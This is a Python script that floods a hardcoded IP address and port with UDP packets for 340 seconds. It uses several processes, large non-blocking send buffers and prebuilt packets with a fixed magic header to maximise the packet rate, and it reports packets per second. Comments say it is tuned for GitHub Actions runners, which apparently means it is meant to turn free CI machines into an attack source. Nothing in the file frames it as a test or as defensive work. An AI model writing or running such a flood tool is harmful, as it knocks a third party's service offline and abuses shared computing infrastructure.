import socket, os, struct, random, time
from multiprocessing import Process, Value, ctypes

TARGET   = "34.0.15.204"
PORT     = 28992
DURATION = 340
MAGIC    = bytes.fromhex("452ab70f")
SIZES    = [9,10,12,14,16,20,22,23,24,27,28,29,30,31,32,
            33,34,36,38,40,42,50,51,53,56,57,59,66,69,77,
            84,87,93,94,104,120,125]

def prebake(n=8000):
    out = []
    for _ in range(n):
        sz   = random.choice(SIZES)
        seq  = struct.pack('>I', random.randint(0, 0xFFFFFF))
        body = os.urandom(max(0, sz - 8))
        out.append(MAGIC + seq + body)
    return out

shared_sent = Value(ctypes.c_uint64, 0)

def worker(wid, duration, sent):
    pkts = prebake(8000)
    n    = len(pkts)
    idx  = (wid * 137) % n

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 32 * 1024 * 1024)
    sock.setblocking(False)
    sock.connect((TARGET, PORT))

    end   = time.time() + duration
    local = 0

    while time.time() < end:
        try:
            sock.send(pkts[idx % n])   # connect() ke baad send() faster than sendto()
            local += 1
            idx   += 1
        except BlockingIOError:
            pass
        except:
            pass

    with sent.get_lock():
        sent.value += local
    sock.close()

def stats(duration, sent):
    start = time.time()
    prev  = 0
    while time.time() - start < duration:
        time.sleep(10)
        cur  = sent.value
        pps  = (cur - prev) / 10
        prev = cur
        print(f"[*] {time.time()-start:.0f}s | {cur:,} pkts | {pps:,.0f} pps", flush=True)

if __name__ == "__main__":
    # github runner = 2 cores → 4 workers sweet spot
    WORKERS = 4

    print(f"[*] {TARGET}:{PORT} | {DURATION}s | {WORKERS} workers", flush=True)

    procs = []

    sp = Process(target=stats, args=(DURATION, shared_sent), daemon=True)
    sp.start()

    for i in range(WORKERS):
        p = Process(target=worker, args=(i, DURATION, shared_sent))
        p.start()
        procs.append(p)

    for p in procs:
        p.join()

    print(f"[*] done — {shared_sent.value:,} total packets", flush=True)
